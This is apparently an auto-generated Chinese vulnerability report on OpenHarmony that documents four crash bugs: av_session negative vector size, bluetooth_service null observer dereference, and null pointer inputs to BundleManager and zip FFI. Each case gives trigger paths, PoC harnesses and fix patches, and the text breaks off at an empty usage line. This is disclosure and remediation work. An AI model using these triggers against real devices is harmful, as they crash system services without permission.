-static void UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol *kcontrol, struct UsbMixerElemInfo *mixElemInfo)
+static void UsbBuildMixerUnitCtlInitKcontrol(struct AudioKcontrol **kcontrol, struct UsbMixerElemInfo *mixElemInfo)
 {
-    kcontrol = &g_usbFeatureUnitCtl;
-    kcontrol->name = (char *)OsalMemCalloc(KCTL_NAME_LEN);
-    if (kcontrol->name == NULL) {
+    *kcontrol = &g_usbFeatureUnitCtl;
+    (*kcontrol)->name = (char *)OsalMemCalloc(KCTL_NAME_LEN);
+    if ((*kcontrol)->name == NULL) {
         AUDIO_DEVICE_LOG_ERR("OsalMemCalloc name is failed");
         OsalMemFree(mixElemInfo->privateData);
         OsalMemFree(mixElemInfo);
         return;
     }
-    kcontrol->privateValue = (unsigned long)(uintptr_t)(void *)mixElemInfo;
-    DListHeadInit(&kcontrol->list);
+    (*kcontrol)->privateValue = (unsigned long)(uintptr_t)(void *)mixElemInfo;
+    DListHeadInit(&(*kcontrol)->list);
 }
 
 static void AudioUsbBuildMixerUnitCtl(struct UsbMixerBuild *state, struct uac_mixer_unit_descriptor *desc,
@@ -1695,7 +1695,7 @@
     /* get min/max values */
     AudioUsbCtlGetMinMaxVal(mixElemInfo, 0, NULL);
 
-    UsbBuildMixerUnitCtlInitKcontrol(kcontrol, mixElemInfo);
+    UsbBuildMixerUnitCtlInitKcontrol(&kcontrol, mixElemInfo);
     len = AudioUsbCheckMappedName(map, kcontrol->name, KCTL_NAME_LEN);
     if (len == 0 && AudioUsbGetTermName(state->audioUsbDriver, usbAudioTerm, kcontrol->name, KCTL_NAME_LEN, 0) == 0) {
         (void)sprintf_s(kcontrol->name, KCTL_NAME_LEN, "Mixer Source %d", mixCtlParam->itemChannels + 1);

```

---

## avsession_cj_array_negsize

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/multimedia/av_session |
| 源码文件 | foundation/multimedia/av_session/frameworks/cj/src/cj_avsession_utils.cpp:166-181（InnerSetWantParamsArrayInt；L169 负 size 进 vector 构造） |
| 关键行号 | [166, 181] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-1284 |

> 源码片段（`foundation/multimedia/av_session/frameworks/cj/src/cj_avsession_utils.cpp:166-181（InnerSetWantParamsArrayInt；L169 负 size 进 vector 构造）` 关键行号 [166, 181]，摘自案例目录 `source_snippet.txt`）：

```c
        for (size_t i = 0; i < size; i++) {
            ao->Set(i, AAFwk::String::Box(strVec[i]));
        }
        wantParams.SetParam(std::string(head->key), ao);
        return true;
    }
    return false;
}

bool InnerSetWantParamsArrayInt(CParameters* head, WantParams &wantParams)
{
    if (head->key == nullptr || head->value == nullptr) { return false; }
    int *intArr = static_cast<int *>(head->value);
    std::vector<int> intVec(intArr, intArr + head->size);
    size_t size = intVec.size();
    sptr<AAFwk::IArray> ao = new (std::nothrow) AAFwk::Array(size, AAFwk::g_IID_IInteger);
    if (ao != nullptr) {
        for (size_t i = 0; i < size; i++) {
            ao->Set(i, AAFwk::Integer::Box(intVec[i]));
        }
        wantParams.SetParam(std::string(head->key), ao);
        return true;
    }
    return false;

```

### 2. 漏洞详细描述

convertCJStructToNative(const CArray&, WantParams&) 只检查外层 cj.size > 0 就进入 SetDataParameters；SetDataParameters 逐元素按 head->valueType 分发，I32_PTR_TYPE 进入 InnerSetWantParamsArrayInt，在 L169 直接 std::vector<int> intVec(intArr, intArr + head->size)。head->size 为 CParameters 的 int64 字段、随调用方 IPC 结构而来，代码中没有任何 >=0/上界校验：负值使迭代器区间反向（intArr + size 位于数组之前），libstdc++ 的区间构造按极大长度计算并抛 std::length_error（cannot create std::vector larger than max_size()），异常未被捕获而终止进程。Bool/Double/FD 三个数组辅助函数同样用 head->size 构造 vector，缺同一校验。

**触发条件**：通过 CJ FFI 调用 FfiMultimediaAVSessionDispatchSessionEvent(sessionId, &event, &args)（或 FfiMultimediaAVSessionSetExtras），令 args.size=1、args.head[0] = {valueType=I32_PTR_TYPE, key="k", value=合法 int 数组, size=-1}：外层 size>0 通过，head->size=-1 进入 L169 → std::length_error → abort。

**影响路径**：FfiMultimediaAVSessionDispatchSessionEvent（cj_avsession_ffi.cpp:114）→ CJAVSessionImpl::DispatchSessionEvent（cj_avsession_impl.cpp:233-236）→ convertCJStructToNative(CArray)（cj_avsession_utils.cpp:1062-1068，仅判 cj.size>0）→ SetDataParameters（:234）→ I32_PTR_TYPE 分支 → InnerSetWantParamsArrayInt（:166）；另一入口 FfiMultimediaAVSessionSetExtras（ffi:60）→ SetExtras（impl:122）→ 同一转换路径

### 3. PoC 源代码

```c
/* Reproduction driver for av_session CJ FFI negative-size vector construction (CWE-1284).
 *
 * Case: avsession_cj_array_negsize
 * Defect: foundation/multimedia/av_session frameworks/cj/src/cj_avsession_utils.cpp
 *   L166-181 InnerSetWantParamsArrayInt:
 *     L169: std::vector<int> intVec(intArr, intArr + head->size);
 *   head->size is the per-element int64_t from the caller's CParameters; only the
 *   outer CArray.size is checked (> 0).  A negative head->size underflows the
 *   iterator range and the vector constructor throws std::length_error; the FFI
 *   export has no try/catch -> process abort.
 *
 * Same file as tools/harness/repro/avsession_negsize/harness.cpp: extracted.inc is
 * the verbatim function (L166-181, gitee master == v6.0 == v7.0); shim.h carries
 * CParameters (cj_avsession_prototypes.h:38-43) and AAFwk test doubles.
 * Build: bash tools/harness/repro/avsession_negsize/build.sh [control]
 */
/* Equivalent ASan harness for av_session CJ FFI negative-size vector construction.
 *
 * Case: avsession_cj_array_negsize
 * Defect: multimedia_av_session frameworks/cj/src/cj_avsession_utils.cpp:166-181
 *   InnerSetWantParamsArrayInt(CParameters* head, WantParams& wantParams)
 *     L169: std::vector<int> intVec(intArr, intArr + head->size);
 *   head->size is an int64_t supplied by the caller (CParameters.size); only the
 *   outer CArray.size is checked (>0), the per-element size is never validated.
 *   A negative head->size makes intArr + size precede the array; the vector range
 *   constructor computes a huge length and throws std::length_error.  The FFI
 *   export (FfiMultimediaAVSessionDispatchSessionEvent /
 *   FfiMultimediaAVSessionSetExtras -> convertCJStructToNative -> SetDataParameters
 *   -> I32_PTR_TYPE branch) has no try/catch, so the exception reaches the caller
 *   boundary as a process abort.
 *
 *   ./build.sh            trigger: head->size = -1 -> std::length_error -> abort
 *   ./build.sh control    head->size = 3  -> returns true
 */
#include "shim.h"

namespace OHOS {
namespace AVSession {
using WantParams = OHOS::AAFwk::WantParams;
#include "extracted.inc"
}  // namespace AVSession
}  // namespace OHOS

int main(int argc, char** argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);

    int values[4] = {1, 2, 3, 4};
    CParameters head;
    memset(&head, 0, sizeof(head));
    head.valueType = 8;                 /* I32_PTR_TYPE in cj_avsession_prototypes.h */
    head.key = const_cast<char*>("k");
    head.value = values;
    head.size = control ? 3 : -1;

    fprintf(stderr, "[run] InnerSetWantParamsArrayInt(key=%s, valueType=%d, size=%lld)\n",
            head.key, head.valueType, (long long)head.size);
    fflush(stderr);

    OHOS::AAFwk::WantParams wp;
    bool ok = OHOS::AVSession::InnerSetWantParamsArrayInt(&head, wp);
    fprintf(stderr, "[run] returned %d\n", ok ? 1 : 0);
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/avsession_negsize/build.sh          # trigger -> std::length_error -> SIGABRT(134)', 'bash tools/harness/repro/avsession_negsize/build.sh control  # size=3 -> returned 1, exit 0']

### 4. 影响分析

**影响的代码模块**：foundation/multimedia/av_session

**影响的功能模块**：foundation/multimedia/av_session · frameworks/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 9cda4e90ae87 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 SetDataParameters 循环内对 head->size 做校验（< 0 直接返回错误；数组类型另加合理上界），或在 InnerSetWantParamsArrayInt/Bool/Double/FD 各自入口校验 head->size。见 cases/avsession_cj_array_negsize/patch.diff（镜像 patches/avsession_cj_array_negsize.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/multimedia/av_session/frameworks/cj/src/cj_avsession_utils.cpp
+++ b/foundation/multimedia/av_session/frameworks/cj/src/cj_avsession_utils.cpp
@@ -240,6 +240,10 @@
     }
     for (uint64_t i = 0; i < parameters.size; i++, head++) {
         auto key = std::string(head->key);
+        if (head->size < 0) {
+            SLOGE("CParameters size is negative!");
+            return AVSESSION_ERROR;
+        }
         if (head->valueType == I32_TYPE) { // int32_t
             wantP.SetParam(key, OHOS::AAFwk::Integer::Box(*static_cast<int32_t *>(head->value)));
         } else if (head->valueType == DOUBLE_TYPE) { // double

```

---

## bt_service_dereg_server_observer_null_deref

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/bluetooth_service |
| 源码文件 | foundation/communication/bluetooth_service/services/bluetooth/ipc/src/bluetooth_socket_stub.cpp:38（无权限注册） |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段：见 `foundation/communication/bluetooth_service/services/bluetooth/ipc/src/bluetooth_socket_stub.cpp:38（无权限注册）`（关键行号 —）。源码级证据记录：服务链三段：bluetooth_socket_stub.cpp L38 memberFuncMap_ 以 STUB_FUNC(DEREGISTER_SERVER_OBSERVER, DeregisterServerObserverInner, nullptr) 注册（权限项 nullptr=无权限要求，对照 CONNECT/LISTEN 均要求 USE_BLUETOOTH+ACCESS_BLUETOOTH）；L121-127 DeregisterServerObserverInner 对 iface_cast(data.ReadRemoteObject()) 无判空即转发（对照同文件 RegisterClientObserverInner L145 有 CHECK_AND_RETURN_LOG_RET 判空，构成修复模式对照）；bluetooth_socket_server.cpp L52-55 DeregisterServerObserver 内 observer->AsObject() 解引用空指针。攻击链：正确 token + 省略 observer 的 Parcel → ReadRemoteObject 返回 null → 服务端 SIGSEGV

### 2. 漏洞详细描述

bluetooth_service 系统进程的 socket 服务端 DEREGISTER_SERVER_OBSERVER 分发链存在无权限要求的空指针解引用：stub 层对 parcel 中的 observer 远端对象不做判空即转发，server 层直接解引用 AsObject()。任意可达蓝牙 socket SA 的应用可造成系统服务进程 SIGSEGV（新识别的安全缺陷候选，未经外部确认）。

**触发条件**：应用取得蓝牙 socket SA 代理（SAMGR 可达）；发送 DEREGISTER_SERVER_OBSERVER（code=2）请求：Parcel 携带正确接口 token（ohos.ipc.IBluetoothSocket）、省略 observer 远端对象。无权限要求（stub 权限项 nullptr），对照 CONNECT/LISTEN 均要求双权限。

**影响路径**：任意应用 → SAMGR 取 BluetoothSocket SA 代理 → SendRequest(DEREGISTER_SERVER_OBSERVER, 正确 token + 无 observer 对象) → 权限检查通过（nullptr） → iface_cast(null) → DeregisterServerObserver → observer->AsObject() SIGSEGV → 蓝牙系统服务进程崩溃（拒绝服务）。服务端 DEREGISTER_CLIENT_OBSERVER 分发实现为空操作（stub 直接回 BT_NO_ERROR 不读 Parcel），故仅 Server 侧这一条可走。

### 3. PoC 源代码

```c
// PoC harness: bluetooth_service DeregisterServerObserver null-observer deref.
//
// Attacker shape (per services/bluetooth/ipc/src/bluetooth_socket_stub.cpp,
// official tree @ 2e9e230): a DEREGISTER_SERVER_OBSERVER (code=2) request whose
// parcel carries the correct interface token but omits the observer remote
// object. The stub reads the observer with iface_cast(data.ReadRemoteObject())
// without a null check and forwards it to BluetoothSocketServer::
// DeregisterServerObserver (virtual override), which dereferences
// observer->AsObject(). memberFuncMap_ registers no permission for this code
// (nullptr => VerifyMultiPermissions returns BT_NO_ERROR), so any app reaching
// the socket SA can trigger it.
//
// The harness instantiates the real BluetoothSocketServer (the class the
// service process runs) from libbluetooth_server.so and drives the inherited
// OnRemoteRequest in-process; the crash frame lands inside the real service
// library at the unguarded DeregisterServerObserver.

#include <cstdint>
#include <iostream>

#include "message_parcel.h"

#include "bluetooth_service_ipc_interface_code.h"
#include "bluetooth_socket_server.h"

int main()
{
    OHOS::Bluetooth::BluetoothSocketServer server;
    OHOS::MessageParcel data;
    OHOS::MessageParcel reply;
    OHOS::MessageOption option;

    if (!data.WriteInterfaceToken(OHOS::Bluetooth::BluetoothSocketStub::GetDescriptor())) {
        std::cout << "case=write_token_failed" << std::endl;
        return 2;
    }
    // Observer remote object deliberately omitted: next ReadRemoteObject() -> null.

    const uint32_t code = static_cast<uint32_t>(OHOS::Bluetooth::DEREGISTER_SERVER_OBSERVER);
    std::cout << "case=bt_server_dereg_null code=" << code << " dispatching" << std::endl;
    int32_t ret = server.OnRemoteRequest(code, data, reply, option);
    std::cout << "case=bt_server_dereg_null returned ret=" << ret << " (no crash)" << std::endl;
    return 0;
}

```

**PoC 使用方法**：
wsl: cd tools/validation_cases && bash run_bt_dereg.sh /home/beichen/oh /home/beichen/oh/out/x86_64_virt <evidence_dir>（一键：编译官方参数 PoC → 真库 OnRemoteRequest → gdb 捕获 → llvm-symbolizer 归因；2026-12-21 复跑 run_exit=139）

### 4. 影响分析

**影响的代码模块**：foundation/communication/bluetooth_service

**影响的功能模块**：bluetooth_service

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v5.1: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v6.0: — not_affected（分支源码核验：分支树无该文件/符号，raw 亦 404）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 工作树检出 @2e9e2 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 2 = 运行实证 1 + 分支源码核验 1；not_affected 4；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

回移双守卫（patch.diff 对 master/v7.0 形态 git apply --check 通过）：DeregisterServerObserverInner 补 CHECK_AND_RETURN_LOG_RET(observer != nullptr, ERR_INVALID_VALUE)（参照同文件 RegisterClientObserverInner 模式）；BluetoothSocketServer::DeregisterServerObserver 补 CHECK_AND_RETURN_LOG 判空。另建议对 v4.1-v6.0 回移键名修正（DEREGISTER_SERVER_OBSERVER 二次赋值改 DEREGISTER_CLIENT_OBSERVER，见 D:/cve_data/gitee_master_dereg_server_observer_null_fix.diff）。

**修复补丁**（`patch.diff`）：
```diff
--- a/services/bluetooth/ipc/src/bluetooth_socket_stub.cpp
+++ b/services/bluetooth/ipc/src/bluetooth_socket_stub.cpp
@@ -123,6 +123,7 @@
     HILOGI("DeregisterServerObserverInner starts");
     sptr<IBluetoothServerSocketObserver> observer =
         OHOS::iface_cast<IBluetoothServerSocketObserver>(data.ReadRemoteObject());
+    CHECK_AND_RETURN_LOG_RET(observer != nullptr, ERR_INVALID_VALUE, "observer is nullptr");
     DeregisterServerObserver(observer);
 
     return NO_ERROR;
--- a/services/bluetooth/server/src/bluetooth_socket_server.cpp
+++ b/services/bluetooth/server/src/bluetooth_socket_server.cpp
@@ -51,6 +51,7 @@
 
 int BluetoothSocketServer::DeregisterServerObserver(const sptr<IBluetoothServerSocketObserver> &observer)
 {
+    CHECK_AND_RETURN_LOG(observer != nullptr, "observer is nullptr");
     socketObserverList_->RemoveObserver(observer->AsObject());
     return NO_ERROR;
 }

```

---

## bundle_cj_ffi_null_cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | interfaces/kits/cj/src/bundle_manager_ffi.cpp:90-120 |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`interfaces/kits/cj/src/bundle_manager_ffi.cpp:90-120` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
        APP_LOGI("BundleManager::FfiOHOSVerifyAbc success");
        return code;
    }

    RetCArrString FfiGetProfileByExtensionAbility(char* moduleName, char* extensionAbilityName, char* metadataName)
    {
        APP_LOGI("BundleManager::FfiGetProfileByExtensionAbility");
        RetCArrString res = { .code = -1, .value = {}};
        auto [status, extensionAbilityInfo] = BundleManagerImpl::GetProfileByExtensionAbility(
            std::string(moduleName), std::string(extensionAbilityName), metadataName);
        if (status != 0) {
            APP_LOGE("FfiGetProfileByExtensionAbility failed, code is %{public}d", status);
            return {status, {}};
        }
        res.code = SUCCESS_CODE;
        res.value = ConvertArrString(extensionAbilityInfo);
        APP_LOGI("BundleManager::FfiGetProfileByExtensionAbility success");
        return res;
    }

    RetCArrString FfiGetProfileByAbility(char* moduleName, char* extensionAbilityName, char* metadataName)
    {
        APP_LOGI("BundleManager::FfiGetProfileByAbility");
        RetCArrString res = { .code = -1, .value = {}};
        auto [status, extensionAbilityInfo] = BundleManagerImpl::GetProfileByAbility(
            std::string(moduleName), std::string(extensionAbilityName), metadataName);
        if (status != 0) {
            APP_LOGE("FfiGetProfileByAbility failed, code is %{public}d", status);
            return {status, {}};
        }
        res.code = SUCCESS_CODE;
        res.value = ConvertArrString(extensionAbilityInfo);
        APP_LOGI("BundleManager::FfiGetProfileByAbility success");
        return res;
    }

    bool FfiBundleManagerCanOpenLink(char* link, int32_t& code)
    {
        std::string cLink(link);

```

### 2. 漏洞详细描述

BundleManager 的 CJ FFI 导出层把调用方传入的 char* 直接交给 std::string 构造，入口处无空指针校验。std::string(const char*) 先做 strlen，传 NULL 即在构造函数内解引用。同文件相邻的 FfiOHOSGetBundleInfo（第 148 行）有 cBundleName 判空，恰恰是这两个 GetProfile 入口没有。

**触发条件**：调用 FfiGetProfileByAbility 并把 moduleName（或 extensionAbilityName）传 NULL：std::string(nullptr) → strlen(NULL) → SIGSEGV。

**影响路径**：应用侧 CJ 代码调用 libcj 导出的 FfiGetProfileByExtensionAbility / FfiGetProfileByAbility（bundle_manager_ffi.cpp:90,106），把 moduleName 或 extensionAbilityName 传空；入口直接执行 std::string(moduleName) / std::string(extensionAbilityName)，进入 strlen(NULL) 解引用。同进程 FFI 调用，无需跨进程权限。

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony CJ BundleManager exported ABI.
 *
 * Case: bundle_cj_ffi_null_cstr (CWE-476)
 * Source: foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/
 *         bundle_manager_ffi.cpp:108-120
 *   RetCArrString FfiGetProfileByAbility(char* moduleName,
 *                                        char* extensionAbilityName,
 *                                        char* metadataName)
 *   {
 *       auto [status, info] = BundleManagerImpl::GetProfileByAbility(
 *           std::string(moduleName), std::string(extensionAbilityName), metadataName);
 *       ...
 *   }
 * No null check on moduleName / extensionAbilityName: std::string(const char*)
 * runs strlen first, so NULL faults inside the constructor.
 *
 * Note the neighbouring FfiOHOSGetBundleInfo (same file, line 148) DOES check
 * its cBundleName — this entry point is the one that does not.
 *
 *   cc -O1 -g -o poc_bundle poc.c -ldl
 *   ./poc_bundle <lib.so> trigger|control
 *
 * control: valid names, expect a non-zero error code and a normal return.
 * trigger: moduleName=NULL, expect SIGSEGV before any IPC call.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct {
    char **head;
    int64_t size;
} CArrString;

typedef struct {
    int32_t code;
    CArrString value;
} RetCArrString;

typedef RetCArrString (*get_profile_fn)(char *moduleName, char *extensionAbilityName, char *metadataName);

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    get_profile_fn fn = (get_profile_fn)dlsym(lib, "FfiGetProfileByAbility");
    if (!fn) {
        fprintf(stderr, "missing FfiGetProfileByAbility\n");
        return 4;
    }

    char *module = strcmp(argv[2], "trigger") ? (char *)"entry" : NULL;
    char *ability = (char *)"EntryAbility";
    char *metadata = (char *)"ohos.extension.metadata";

    printf("case=bundle_profile_%s module=%s ability=%s\n",
           argv[2], module ? module : "NULL", ability);
    fflush(stdout);

    RetCArrString ret = fn(module, ability, metadata);
    printf("case=bundle_profile_%s returned code=%d size=%lld\n",
           argv[2], ret.code, (long long)ret.value.size);
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：foundation/bundlemanager/bundle_framework

**影响的功能模块**：foundation/bundlemanager/bundle_framework · interfaces/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 89882654172b 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

两个 GetProfile 入口统一前置判空，返回 ERROR_PARAM_CHECK_ERROR。

**修复补丁**（`patch.diff`）：
```diff
# 建议补丁（bundle_cj_ffi_null_cstr）——基于源码审阅生成，未构建验证
# 口径：两个 GetProfile 入口统一前置判空，返回 ERROR_PARAM_CHECK_ERROR
# 基线：/d/oh-full 快照对应检出（见 case.json）
# 生成：2026-12-17
--- a/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/bundle_manager_ffi.cpp
+++ b/foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/bundle_manager_ffi.cpp
@@ -91,6 +91,11 @@
     {
         APP_LOGI("BundleManager::FfiGetProfileByExtensionAbility");
         RetCArrString res = { .code = -1, .value = {}};
+        if (moduleName == nullptr || extensionAbilityName == nullptr) {
+            APP_LOGE("FfiGetProfileByExtensionAbility moduleName or extensionAbilityName is nullptr");
+            res.code = ERROR_PARAM_CHECK_ERROR;
+            return res;
+        }
         auto [status, extensionAbilityInfo] = BundleManagerImpl::GetProfileByExtensionAbility(
             std::string(moduleName), std::string(extensionAbilityName), metadataName);
         if (status != 0) {
@@ -107,6 +112,11 @@
     {
         APP_LOGI("BundleManager::FfiGetProfileByAbility");
         RetCArrString res = { .code = -1, .value = {}};
+        if (moduleName == nullptr || extensionAbilityName == nullptr) {
+            APP_LOGE("FfiGetProfileByAbility moduleName or extensionAbilityName is nullptr");
+            res.code = ERROR_PARAM_CHECK_ERROR;
+            return res;
+        }
         auto [status, extensionAbilityInfo] = BundleManagerImpl::GetProfileByAbility(
             std::string(moduleName), std::string(extensionAbilityName), metadataName);
         if (status != 0) {

```

---

## bundle-cj-zip-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework |
| 源码文件 | foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/zip_ffi.cpp:408-418（FfiBundleManagerZipCompress：L410 `*errCode = 0;` 先于 L411 参数校验） |
| 关键行号 | [408, 594] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/bundlemanager/bundle_framework/interfaces/kits/cj/src/zip_ffi.cpp:408-418（FfiBundleManagerZipCompress：L410 `*errCode = 0;` 先于 L411 参数校验）` 关键行号 [408, 594]，摘自案例目录 `source_snippet.txt`）：

```c
{
    delete static_cast<CjZipEntity*>(ffiInst);
}

FFI_EXPORT void FfiBundleManagerZipCompress(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
{
    *errCode = 0;
    if (ffiInst == nullptr || param == nullptr) {
        *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
        APP_LOGE("FfiBundleManagerZipCompress param check failed");
        return;
    }
    auto entity = static_cast<CjZipEntity*>(ffiInst);
    *errCode = entity->Compress(param);
    return;
}

FFI_EXPORT void FfiBundleManagerZipCompress2(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
{

```

### 2. 漏洞详细描述

zip_ffi.cpp:410 `FfiBundleManagerZipCompress` 在检查 ffiInst/param 之前执行 `*errCode = 0;`，errCode 本身未判空；同文件 FfiBundleManagerZipCompress2/CompressBound/Deflate/DeflateEnd/DeflateInit2/GetZStream/Inflate/InflateEnd/InflateInit/InflateInit2/UnCompress/GetOriginalSize，以及 gzip_ffi.cpp:145-231 的 8 个 GZip 入口、checksum_ffi.cpp:49 的 ChecksumCrc32 全部同形（`*errCode = 0;` 为函数首条语句或首条可执行语句之一）。传 errCode=NULL 即空指针写。上游 6.0/7.0/master 仍同形无修复。

**触发条件**：先调用 FfiBundleManagerZipInstCreate() 取得合法实例；再调用 FfiBundleManagerZipCompress(inst, &ZipCompressParam{destBuf,destBufLen=128,srcBuf,srcBufLen=14,level=6}, nullptr)。对照：errCode 指向有效 int32 时返回 err=0、outStatus=0、outDestLen=22。

**影响路径**：FfiBundleManagerZipCompress（zip_ffi.cpp:408）；同族含 zip_ffi.cpp 13 个、gzip_ffi.cpp 8 个、checksum_ffi.cpp 1 个导出入口（共 22 个）

### 3. PoC 源代码

```c
/* Real-library client for bundle_framework CJ zip FFI null errCode deref.
 *
 * Target: real libcj_bundle_manager_ffi.z.so
 *   FfiBundleManagerZipCompress(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
 *   FfiBundleManagerGetOriginalSize(const char* path, int32_t* errCode)
 *
 * Every exported zip/gzip/checksum FFI entry stores `*errCode = 0` before
 * validating errCode.  Passing errCode=nullptr writes to address 0 -> SIGSEGV.
 *
 *   ./client <lib> control  -> valid errCode, compress "hello", returns normally
 *   ./client <lib> trigger  -> errCode=nullptr, compress "hello"
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct ZipCompressParam {
    uint8_t* destBuf;
    int64_t destBufLen;
    uint8_t* srcBuf;
    int64_t srcBufLen;
    int32_t outStatus;
    int64_t outDestLen;
    int32_t level;
};

using InstCreateFn = void* (*)();
using InstDestroyFn = void (*)(void*);
using CompressFn = void (*)(void*, ZipCompressParam*, int32_t*);
using OriginalSizeFn = int64_t (*)(const char*, int32_t*);

int main(int argc, char** argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void* h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create = reinterpret_cast<InstCreateFn>(dlsym(h, "FfiBundleManagerZipInstCreate"));
    auto destroy = reinterpret_cast<InstDestroyFn>(dlsym(h, "FfiBundleManagerZipInstDestroy"));
    auto compress = reinterpret_cast<CompressFn>(dlsym(h, "FfiBundleManagerZipCompress"));
    if (create == nullptr || destroy == nullptr || compress == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    void* inst = create();
    uint8_t dest[128] = {0};
    const char src[] = "hello-real-lib";
    ZipCompressParam param = { dest, 128, reinterpret_cast<uint8_t*>(const_cast<char*>(src)),
        static_cast<int64_t>(sizeof(src) - 1), -1, -1, 6 };
    int32_t err = -1;
    int32_t* errPtr = control ? &err : nullptr;
    fprintf(stderr, "[run] %s FfiBundleManagerZipCompress(inst=%p, destBufLen=%lld, errCode=%p)\n",
        control ? "control" : "trigger", inst, static_cast<long long>(param.destBufLen),
        static_cast<void*>(errPtr));
    fflush(stderr);
    compress(inst, &param, errPtr);
    fprintf(stderr, "[run] returned err=%d outStatus=%d outDestLen=%lld\n",
        err, param.outStatus, static_cast<long long>(param.outDestLen));
    fflush(stderr);
    destroy(inst);
    return 0;
}

```

**PoC 使用方法**：
